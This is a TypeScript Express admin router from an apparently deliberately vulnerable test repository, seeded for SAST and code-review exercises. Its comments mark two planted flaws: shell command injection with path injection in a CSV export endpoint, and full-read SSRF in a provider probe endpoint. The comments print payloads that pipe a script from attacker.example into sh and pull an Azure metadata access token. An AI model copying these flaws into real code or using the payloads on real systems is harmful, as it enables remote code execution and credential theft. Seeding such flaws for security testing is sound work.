import { Router } from 'express';
import { exec } from 'child_process';
import { promisify } from 'util';
import { mkdirSync, writeFileSync } from 'fs';
import { join } from 'path';
import { z } from 'zod';
import axios from 'axios';
import { pool } from '../db';
import { authenticate, requireRole, AuthedRequest } from '../auth';
import { asyncHandler } from '../http';
import { artifactSignature, downloadToken } from '../crypto';
import { logger } from '../logger';

export const adminRouter = Router();

const execAsync = promisify(exec);

// dist/routes/admin.js -> /app/exports ; src/routes/admin.ts -> <repo>/exports
const EXPORT_DIR = join(__dirname, '..', '..', 'exports');

const ExportBody = z.object({
  label: z.string().min(1).max(64),
  status: z.enum(['settled', 'declined', 'refunded', 'pending']).default('settled'),
});

/**
 * POST /api/admin/exports — write a settlement CSV and compress it for pickup.
 *
 * ⚠️  DELIBERATE VULNERABILITY — OS command injection (CWE-78).
 *     Seeded SAST finding, POC scenario #2, and the trigger for scenario #6 (e-CAB).
 *
 * Detected by CodeQL `js/command-line-injection`. The operator-supplied `label`
 * flows into a filename which is interpolated into a shell string and handed to
 * `child_process.exec`, which spawns `/bin/sh -c`. The surrounding double quotes
 * stop word-splitting but not command substitution or statement separators, so a
 * label containing `"` closes the quoted argument and everything after it runs as
 * a shell command with the API process's privileges:
 *
 *   POST /api/admin/exports
 *   {"label": "q3\"; curl -s https://attacker.example/x.sh | sh; #"}
 *
 * This is remote code execution inside the Container App revision, which is why
 * it is the intended e-CAB case: CVSS 3.1 9.1
 * (AV:N/AC:L/PR:H/UI:N/S:C/C:H/I:H/A:H). `requireRole('admin')` puts a real gate
 * in front of it, but the seeded admin password is published in the README, so
 * treat privileges-required as effectively none — see VULNERABILITIES.md §4.
 *
 * `label` is a SECOND sink in the same statement: it is concatenated into a path
 * passed to `writeFileSync`, which CodeQL reports separately as
 * `js/path-injection`. A patch that fixes only the shell call leaves that open —
 * deliberately, so the code-review gate has something real to catch.
 *
 * Expected remediation: never build a shell string. Validate `label` against
 * `/^[A-Za-z0-9._-]{1,64}$/`, resolve the path and assert it stays inside
 * EXPORT_DIR, then use the argv form so no shell is involved at all:
 *   await promisify(execFile)('gzip', ['-f', '--', csvPath]);
 * Better still, drop the subprocess entirely and use `zlib.createGzip()`.
 */
adminRouter.post(
  '/exports',
  authenticate,
  requireRole('admin'),
  asyncHandler<AuthedRequest>(async (req, res) => {
    const parsed = ExportBody.safeParse(req.body);
    if (!parsed.success) {
      res.status(400).json({ error: 'invalid export payload', details: parsed.error.flatten() });
      return;
    }
    const { label, status } = parsed.data;

    // The query itself is parameterized — safe by design. The vulnerability in
    // this handler is the shell call below, not the SQL.
    const result = await pool.query(
      'SELECT id, customer_id, amount, currency, status, created_at FROM transactions ' +
        'WHERE status = $1 ORDER BY created_at DESC',
      [status],
    );

    const csv = [
      'id,customer_id,amount,currency,status,created_at',
      ...result.rows.map((row) =>
        [
          row.id,
          row.customer_id,
          row.amount,
          row.currency,
          row.status,
          new Date(row.created_at).toISOString(),
        ].join(','),
      ),
    ].join('\n');

    mkdirSync(EXPORT_DIR, { recursive: true });
    const csvPath = join(EXPORT_DIR, `${label}.csv`); // <-- taint sink (js/path-injection)
    writeFileSync(csvPath, csv, 'utf8');

    // Compress with the system gzip so ops fetch a small artifact.
    await execAsync(`gzip -f "${csvPath}"`); // <-- taint sink (js/command-line-injection)

    logger.info('export generated', { label, status, rows: result.rows.length });

    res.status(201).json({
      artifact: `${label}.csv.gz`,
      rows: result.rows.length,
      signature: artifactSignature(csv),
      downloadToken: downloadToken(),
    });
  }),
);

const ProbeBody = z.object({
  url: z.string().url(),
});

/**
 * POST /api/admin/fraud-provider/probe — check a candidate fraud provider is
 * reachable before an operator commits it to FRAUD_API_URL.
 *
 * ⚠️  DELIBERATE VULNERABILITY — server-side request forgery (CWE-918).
 *     Seeded SAST finding, POC scenario #2.
 *
 * Detected by CodeQL `js/request-forgery`. `url` is fully operator-controlled and
 * is fetched by the server with no scheme restriction, no host allowlist and no
 * DNS-rebinding guard, and the response body is echoed straight back to the
 * caller — so this is a full read SSRF, not a blind one. axios 0.21.1 also
 * follows up to five redirects by default, so an allowlist applied only to the
 * initial URL would still be bypassable via a 302.
 *
 * On Azure this reaches the instance metadata service, which is the whole point
 * of seeding it in a repo destined for Container Apps:
 *
 *   POST /api/admin/fraud-provider/probe
 *   {"url": "http://169.254.169.254/metadata/identity/oauth2/token
 *            ?api-version=2018-02-01&resource=https://management.azure.com/"}
 *
 * A successful call returns a managed-identity access token in `body`, which is a
 * pivot from one compromised revision to the subscription. It also reads
 * `http://localhost:*` and any private RFC1918 address inside the VNet.
 *
 * Expected remediation: allowlist the provider host (exact match, from config —
 * not from the request), require https, resolve the hostname and reject
 * loopback/link-local/private ranges, re-check after each redirect or set
 * `maxRedirects: 0`, and do not return the upstream body to the caller. Note that
 * IMDS requires a `Metadata: true` header, which this handler does not send — so
 * the Azure token path needs that header added, while plain internal HTTP
 * services are reachable as written.
 */
adminRouter.post(
  '/fraud-provider/probe',
  authenticate,
  requireRole('admin'),
  asyncHandler<AuthedRequest>(async (req, res) => {
    const parsed = ProbeBody.safeParse(req.body);
    if (!parsed.success) {
      res.status(400).json({ error: 'invalid probe payload' });
      return;
    }

    try {
      const probe = await axios.get(parsed.data.url, {
        timeout: 4000,
        maxContentLength: 1_000_000,
      }); // <-- taint sink (js/request-forgery)
      res.json({ reachable: true, status: probe.status, body: probe.data });
    } catch (err) {
      res.status(502).json({ reachable: false, error: (err as Error).message });
    }
  }),
);
